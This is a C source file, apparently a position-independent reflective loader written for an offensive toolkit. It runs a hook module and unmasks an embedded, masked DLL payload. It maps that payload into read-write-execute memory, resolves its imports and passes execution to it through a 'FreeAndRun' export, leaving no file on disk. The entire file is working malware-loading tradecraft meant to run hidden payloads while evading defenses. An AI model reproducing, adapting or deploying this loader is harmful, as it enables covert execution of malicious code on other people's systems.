#include <windows.h>
#include "tcg.h"

_RESOURCE g_dll[0] __attribute__( ( section( "dll" ) ) );
char      g_pico[0] __attribute__( ( section( "pico" ) ) );

WINBASEAPI LPVOID WINAPI  KERNEL32$VirtualAlloc( LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect );
WINBASEAPI WINBOOL WINAPI KERNEL32$VirtualFree( LPVOID lpAddress, SIZE_T dwSize, DWORD dwFreeType );

#define memset( x, y, z ) __stosb( (unsigned char*)x, y, z );
#define memcpy( x, y, z ) __movsb( (unsigned char*)x, (unsigned char*)y, z );

/* interface to hook modules */
void __attribute__( ( noinline ) ) setupHooks( char* srchooks, char* dsthooks, DLLDATA* data, char* dstdll ) { __asm__ __volatile__( "" ); }

/* interface to transform modules */
void __attribute__( ( noinline ) ) recover( _RESOURCE* rsrc ) { __asm__ __volatile__( "" ); }

DWORD __ror13_FreeAndRun();
typedef void(*FREEANDRUNFUNC)(char * loader, char * dllEntry, char * dllBase);

char* SetupCOFF( IMPORTFUNCS* funcs, char* srcData ) {
    char* dstCode = NULL;
    char* dstData = NULL;

    /* allocate memory, we're combining everything into one memory region */
    dstCode = KERNEL32$VirtualAlloc( NULL, PicoCodeSize( srcData ) + PicoDataSize( srcData ), MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE );
    dstData = dstCode + PicoCodeSize( srcData );

    /* load our pico into our destination address, thanks! */
    PicoLoad( funcs, srcData, dstCode, dstData );

    return dstCode;
}

void go() {
    IMPORTFUNCS funcs;
    DLLDATA     dll_data;

    funcs.GetProcAddress = GetProcAddress;
    funcs.LoadLibraryA   = LoadLibraryA;

    /* load and run hooks PICO */
    char* dst_pico = SetupCOFF( &funcs, g_pico );
    PicoEntryPoint( g_pico, dst_pico )( (char*)&funcs );

    /* unmask dll payload */
    _RESOURCE* rsrc_rw = (_RESOURCE*)KERNEL32$VirtualAlloc( NULL, g_dll->length, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE );
    memcpy( rsrc_rw, g_dll, g_dll->length + 4 );
    recover( rsrc_rw );


    /* load dll */
    ParseDLL( rsrc_rw->value, &dll_data );
    void* dll_code = KERNEL32$VirtualAlloc( NULL, SizeOfDLL( &dll_data ), MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE );
    LoadDLL( &dll_data, rsrc_rw->value, dll_code );
    ProcessImports( &funcs, &dll_data, dll_code );


    /* call setupHooks of user-specified hooks modules */
    setupHooks( g_pico, dst_pico, &dll_data, dll_code );

    /* resolve dll entry point */
    void* dll_entry = EntryPoint( &dll_data, dll_code );

    /* free rsrc */
    KERNEL32$VirtualFree( rsrc_rw, 0, MEM_RELEASE );

    /* pass execution to FreeAndRun PICO export */
    ((FREEANDRUNFUNC)PicoGetExport(g_pico, dst_pico, __ror13_FreeAndRun()))(__text_begin(), dll_entry, dll_code);
}